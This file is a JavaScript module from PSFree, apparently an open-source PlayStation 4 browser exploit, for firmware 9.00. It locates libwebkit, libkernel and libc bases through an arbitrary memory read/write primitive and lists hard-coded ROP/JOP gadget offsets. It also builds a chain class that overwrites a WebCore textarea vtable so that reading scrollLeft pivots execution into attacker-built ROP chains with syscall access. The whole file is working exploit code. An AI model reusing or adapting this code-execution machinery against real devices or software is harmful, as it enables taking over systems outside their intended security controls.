/* Copyright (C) 2024 anonymous

This file is part of PSFree.

PSFree is free software: you can redistribute it and/or modify
it under the terms of the GNU Affero General Public License as
published by the Free Software Foundation, either version 3 of the
License, or (at your option) any later version.

PSFree is distributed in the hope that it will be useful,
but WITHOUT ANY WARRANTY; without even the implied warranty of
MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
GNU Affero General Public License for more details.

You should have received a copy of the GNU Affero General Public License
along with this program.  If not, see <https://www.gnu.org/licenses/>.  */

import { log } from '../module/utils.mjs';
import { mem } from '../module/mem.mjs';
import { KB} from '../module/constants.mjs';
import { ChainBase } from '../module/chain.mjs';

import {
    find_base,
    get_view_vector,
    resolve_import,
    init_syscall_array,
} from '../module/memtools.mjs';

import * as rw from '../module/rw.mjs';

const origin = window.origin;
const port = '8000';
const url = `${origin}:${port}`;

const syscall_array = [];

const offset_textarea_impl = 0x18;

const offset_wk_stack_chk_fail = 0x178;
const offset_wk_memcpy = 0x188;

export let libwebkit_base = null;
export let libkernel_base = null;
export let libc_base = null;

const ta_jop1 = `
mov rdi, qword ptr [rsi + 0x18]
mov rax, qword ptr [rdi]
call qword ptr [rax + 0xb8]
`;
const ta_jop2 = `
pop rsi
jmp qword ptr [rax + 0x1c]
`;
const ta_jop3 = `
mov rdi, qword ptr [rax + 8]
mov rax, qword ptr [rdi]
jmp qword ptr [rax + 0x30]
`;
const jop2 = `
push rbp
mov rbp, rsp
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x58]
`;
const jop3 = `
mov rdx, qword ptr [rax + 0x18]
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x10]
`;
const jop4 = `
push rdx
jmp qword ptr [rax]
`;
const jop5 = 'pop rsp; ret';

const rop_epilogue = 'leave; ret';

const webkit_gadget_offsets = new Map(Object.entries({
    'pop rax; ret' : 0x0000000000051a12,
    'pop rbx; ret' : 0x00000000000be5d0,
    'pop rcx; ret' : 0x00000000000657b7,
    'pop rdx; ret' : 0x000000000000986c,
    'pop rbp; ret' : 0x00000000000000b6,
    'pop rsi; ret' : 0x000000000001f4d6,
    'pop rdi; ret' : 0x0000000000319690,
    'pop rsp; ret' : 0x000000000004e293,
    'pop r8; ret' : 0x00000000001a7ef1,
    'pop r9; ret' : 0x0000000000422571,
    'pop r10; ret' : 0x0000000000e9e1d1,
    'pop r11; ret' : 0x00000000012b1d51,
    'pop r12; ret' : 0x000000000085ec71,
    'pop r13; ret' : 0x00000000001da461,
    'pop r14; ret' : 0x0000000000685d73,
    'pop r15; ret' : 0x00000000006ab3aa,
    'ret' : 0x0000000000000032,
    'leave; ret' : 0x000000000008db5b,
    'mov rax, qword ptr [rax]; ret' : 0x00000000000241cc,
    'mov qword ptr [rdi], rax; ret' : 0x000000000000613b,
    'mov dword ptr [rdi], eax; ret' : 0x000000000000613c,
    'mov dword ptr [rax], esi; ret' : 0x00000000005c3482,
    [jop2] : 0x0000000000683800,
    [jop3] : 0x0000000000303906,
    [jop4] : 0x00000000028bd332,
    [jop5] : 0x000000000004e293,
    [ta_jop1] : 0x00000000004e62a4,
    [ta_jop2] : 0x00000000021fce7e,
    [ta_jop3] : 0x00000000019becb4,
}));

const libc_gadget_offsets = new Map(Object.entries({
    'getcontext' : 0x24f04,
    'setcontext' : 0x29448,
}));

const libkernel_gadget_offsets = new Map(Object.entries({
    '__error' : 0xCB80,
}));

export const gadgets = new Map();

function get_bases() {
    const textarea = document.createElement('textarea');
    const webcore_textarea = mem.addrof(textarea).readp(offset_textarea_impl);
    const textarea_vtable = webcore_textarea.readp(0);
    const libwebkit_base = find_base(textarea_vtable, true, true);

    const stack_chk_fail_import =
        libwebkit_base
        .add(offset_wk_stack_chk_fail)
    ;
    const stack_chk_fail_addr = resolve_import(
        stack_chk_fail_import,
        true,
        true
    );
    const libkernel_base = find_base(stack_chk_fail_addr, true, true);

    const memcpy_import = libwebkit_base.add(offset_wk_memcpy);
    const memcpy_addr = resolve_import(memcpy_import, true, true);
    const libc_base = find_base(memcpy_addr, true, true);

    return [
        libwebkit_base,
        libkernel_base,
        libc_base,
    ];
}

export function init_gadget_map(gadget_map, offset_map, base_addr) {
    for (const [insn, offset] of offset_map) {
        gadget_map.set(insn, base_addr.add(offset));
    }
}

class Chain900Base extends ChainBase {
    constructor() {
        super();

        this._clean_branch_ctx();
        this.flag = new Uint8Array(8);
        this.flag_addr = get_view_vector(this.flag);
        this.jmp_target = new Uint8Array(0x100);
        rw.write64(this.jmp_target, 0x1c, this.get_gadget(jop4));
        rw.write64(this.jmp_target, 0, this.get_gadget(jop5));

        this.is_saved = false;
        this.is_stale = false;
        this.position = 0;
        const jmp_buf_size = 0xc8;
        this.jmp_buf = new Uint8Array(jmp_buf_size);
        this.jmp_buf_p = get_view_vector(this.jmp_buf);
    }

    push_end() {
        this.push_gadget(rop_epilogue);
    }

    check_is_branching() {
        if (this.is_branch_ctx) {
            throw Error('chain is still branching, end it before running');
        }
    }

    push_value(value) {
        super.push_value(value);

        if (this.is_branch_ctx) {
            this.branch_position += 8;
        }
    }

    _clean_branch_ctx() {
        this.is_branch_ctx = false;
        this.branch_position = null;
        this.delta_slot = null;
        this.rsp_slot = null;
        this.rsp_position = null;
    }

    clean() {
        super.clean();
        this._clean_branch_ctx();
        this.is_saved = false;
        this.is_stale = false;
        this.position = 0;
    }

    push_get_retval() {
        this.push_gadget('pop rdi; ret');
        this.push_value(this.retval_addr);
        this.push_gadget('mov qword ptr [rdi], rax; ret');
    }

    push_clear_errno() {
        this.push_call(this.get_gadget('__error'));
        this.push_gadget('pop rsi; ret');
        this.push_value(0);
        this.push_gadget('mov dword ptr [rax], esi; ret');
    }

    push_get_errno() {
        this.push_gadget('pop rdi; ret');
        this.push_value(this.errno_addr);

        this.push_call(this.get_gadget('__error'));

        this.push_gadget('mov rax, qword ptr [rax]; ret');
        this.push_gadget('mov dword ptr [rdi], eax; ret');
    }

    check_stale() {
        if (this.is_stale) {
            throw Error('chain already ran, clean it first');
        }
        this.is_stale = true;
    }

    check_is_empty() {
        if (this.position === 0) {
            throw Error('chain is empty');
        }
    }
}

export class Chain900 extends Chain900Base {
    constructor() {
        super();

        const textarea = document.createElement('textarea');
        this.textarea = textarea;
        const js_ta = mem.addrof(textarea);
        const webcore_ta = js_ta.readp(0x18);
        this.webcore_ta = webcore_ta;

        const vtable = new Uint8Array(0x200);
        const old_vtable_p = webcore_ta.readp(0);
        this.vtable = vtable;
        this.old_vtable_p = old_vtable_p;

        rw.write64(vtable, 0x1b8, this.get_gadget(ta_jop1));
        rw.write64(vtable, 0xb8, this.get_gadget(ta_jop2));
        rw.write64(vtable, 0x1c, this.get_gadget(ta_jop3));

        const rax_ptrs = new Uint8Array(0x100);
        const rax_ptrs_p = get_view_vector(rax_ptrs);
        this.rax_ptrs = rax_ptrs;

        rw.write64(rax_ptrs, 0x30, this.get_gadget(jop2));
        rw.write64(rax_ptrs, 0x58, this.get_gadget(jop3));
        rw.write64(rax_ptrs, 0x10, this.get_gadget(jop4));
        rw.write64(rax_ptrs, 0, this.get_gadget(jop5));
        rw.write64(this.rax_ptrs, 0x18, this.stack_addr);

        const jop_buffer = new Uint8Array(8);
        const jop_buffer_p = get_view_vector(jop_buffer);
        this.jop_buffer = jop_buffer;

        rw.write64(jop_buffer, 0, rax_ptrs_p);

        rw.write64(vtable, 8, jop_buffer_p);
    }

    run() {
        this.check_stale();
        this.check_is_empty();
        this.check_is_branching();

        this.webcore_ta.write64(0, get_view_vector(this.vtable));
        this.textarea.scrollLeft;
        this.webcore_ta.write64(0, this.old_vtable_p);
    }
}
export const Chain = Chain900;

export function init(Chain) {
    [libwebkit_base, libkernel_base, libc_base] = get_bases();

    init_gadget_map(gadgets, webkit_gadget_offsets, libwebkit_base);
    init_gadget_map(gadgets, libc_gadget_offsets, libc_base);
    init_gadget_map(gadgets, libkernel_gadget_offsets, libkernel_base);
    init_syscall_array(syscall_array, libkernel_base, 300 * KB);
    log('syscall_array:');
    log(syscall_array);
    Chain.init_class(gadgets, syscall_array);
}

log('Chain900');
